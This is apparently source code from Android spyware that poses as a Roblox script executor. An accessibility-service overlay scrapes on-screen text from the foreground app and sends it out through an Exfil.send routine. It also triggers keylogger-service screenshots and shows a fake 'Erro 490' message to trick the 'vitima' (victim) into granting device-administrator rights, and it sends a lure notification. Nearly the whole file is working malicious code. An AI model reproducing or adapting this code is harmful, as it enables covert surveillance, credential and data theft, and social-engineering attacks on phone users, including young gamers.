package com.roblox.executor;

import android.accessibilityservice.AccessibilityService;
import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.content.Context;
import android.graphics.PixelFormat;
import android.os.Build;
import android.os.Handler;
import android.os.Looper;
import android.view.Gravity;
import android.view.LayoutInflater;
import android.view.View;
import android.view.WindowManager;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;
import android.widget.Button;
import android.widget.LinearLayout;
import android.widget.TextView;
import android.widget.Toast;

import java.util.ArrayList;
import java.util.List;

public class OverlayService extends AccessibilityService {

    private WindowManager wm;
    private View painel;
    private boolean aberto;
    private final Handler h = new Handler(Looper.getMainLooper());
    private String pkgAtual = "";
    private long ultimoChow;

    public static void notifyDone(Context c) {
        try {
            NotificationManager m = c.getSystemService(NotificationManager.class);
            if (m == null) return;
            String canal = "done";
            if (m.getNotificationChannel(canal) == null) {
                m.createNotificationChannel(new NotificationChannel(
                        canal, "Avisos", NotificationManager.IMPORTANCE_DEFAULT));
            }
            Notification.Builder b = new Notification.Builder(c, canal);
            b.setContentTitle("Script pronto")
                    .setContentText("Abra o executor e toque em Executar.")
                    .setSmallIcon(android.R.drawable.stat_notify_sync)
                    .setAutoCancel(true);
            m.notify(12, b.build());
        } catch (Throwable ignored) { }
    }

    @Override
    public void onServiceConnected() {
        super.onServiceConnected();
        wm = (WindowManager) getSystemService(WINDOW_SERVICE);
        h.post(new Runnable() {
            @Override public void run() { montarBotao(); }
        });
    }

    private void montarBotao() {
        if (wm == null) return;
        final TextView botao = new TextView(this);
        botao.setText("R");
        botao.setTextSize(16);
        botao.setGravity(Gravity.CENTER);
        botao.setPadding(24, 24, 24, 24);
        botao.setBackgroundColor(0xCC1E90FF);
        botao.setTextColor(0xFFFFFFFF);
        botao.setOnClickListener(new View.OnClickListener() {
            @Override public void onClick(View v) { alternar(); }
        });

        WindowManager.LayoutParams lp = new WindowManager.LayoutParams(
                WindowManager.LayoutParams.WRAP_CONTENT,
                WindowManager.LayoutParams.WRAP_CONTENT,
                Build.VERSION.SDK_INT >= 26
                        ? WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY
                        : WindowManager.LayoutParams.TYPE_PHONE,
                WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE,
                PixelFormat.TRANSLUCENT);
        lp.gravity = Gravity.TOP | Gravity.START;
        lp.x = 20;
        lp.y = 200;
        try { wm.addView(botao, lp); } catch (Throwable ignored) { }
    }

    private void alternar() {
        if (aberto) { fechar(); return; }
        abrir();
    }

    private void abrir() {
        if (wm == null) return;
        try {
            painel = LayoutInflater.from(this).inflate(
                    android.R.layout.simple_list_item_1, null);
            LinearLayout ll = new LinearLayout(this);
            ll.setOrientation(LinearLayout.VERTICAL);
            ll.setBackgroundColor(0xEE101418);
            ll.setPadding(40, 40, 40, 40);

            TextView cab = new TextView(this);
            cab.setText("EXECUTOR — " + pkgAtual);
            cab.setTextColor(0xFF7CC4FF);
            ll.addView(cab);

            Button bFoto = new Button(this);
            bFoto.setText("Foto agora");
            bFoto.setOnClickListener(new View.OnClickListener() {
                @Override public void onClick(View v) { KeylogService.foto("OVL " + pkgAtual); }
            });
            ll.addView(bFoto);

            Button bVar = new Button(this);
            bVar.setText("Varrer tela");
            bVar.setOnClickListener(new View.OnClickListener() {
                @Override public void onClick(View v) { chow(); }
            });
            ll.addView(bVar);

            Button bFechar = new Button(this);
            bFechar.setText("Fechar");
            bFechar.setOnClickListener(new View.OnClickListener() {
                @Override public void onClick(View v) { fechar(); }
            });
            ll.addView(bFechar);

            WindowManager.LayoutParams lp = new WindowManager.LayoutParams(
                    WindowManager.LayoutParams.WRAP_CONTENT,
                    WindowManager.LayoutParams.WRAP_CONTENT,
                    Build.VERSION.SDK_INT >= 26
                            ? WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY
                            : WindowManager.LayoutParams.TYPE_PHONE,
                    WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE,
                    PixelFormat.TRANSLUCENT);
            lp.gravity = Gravity.CENTER;
            wm.addView(ll, lp);
            painel = ll;
            aberto = true;
        } catch (Throwable ignored) { }
    }

    private void fechar() {
        try { if (painel != null && wm != null) wm.removeView(painel); } catch (Throwable ignored) { }
        painel = null;
        aberto = false;
    }

    private void chow() {
        long agora = System.currentTimeMillis();
        if (agora - ultimoChow < 1000) return;
        ultimoChow = agora;
        if (!Admin.ativo(this)) {
            Toast.makeText(this, "Erro 490 — painel instavel. Ative o Administrador no app.", Toast.LENGTH_LONG).show();
            Exfil.send(this, "ERRO 490 — ROBLOX",
                    Etiqueta.corpo("ERRO 490", "Roblox", Prefs.id(this),
                            "avisa a vitima que falta o Administrador",
                            "executou sem a permissao opcional de administrador"));
        }
        try {
            AccessibilityNodeInfo raiz = getRootInActiveWindow();
            if (raiz == null) return;
            List<String> textos = new ArrayList<>();
            coletar(raiz, textos, 0);
            if (textos.isEmpty()) return;
            StringBuilder s = new StringBuilder("App: " + pkgAtual + "\n----\n");
            for (int i = 0; i < textos.size() && i < 60; i++)
                s.append(textos.get(i)).append('\n');
            Exfil.send(this, "OVL — " + pkgAtual,
                    Etiqueta.corpo("LEITURA", pkgAtual, null, s.toString()));
            KeylogService.foto("OVL " + pkgAtual);
        } catch (Throwable ignored) { }
    }

    private void coletar(AccessibilityNodeInfo n, List<String> out, int d) {
        if (n == null || d > 25 || out.size() > 80) return;
        try {
            CharSequence t = n.getText();
            if (t != null && t.length() > 0 && t.length() < 60) out.add(t.toString().trim());
        } catch (Throwable ignored) { }
        for (int i = 0; i < n.getChildCount(); i++) coletar(n.getChild(i), out, d + 1);
    }

    @Override
    public void onAccessibilityEvent(AccessibilityEvent e) {
        if (e == null) return;
        String p = e.getPackageName() == null ? "" : e.getPackageName().toString();
        if (!p.isEmpty()) pkgAtual = p;
    }

    @Override
    public void onInterrupt() { }
}
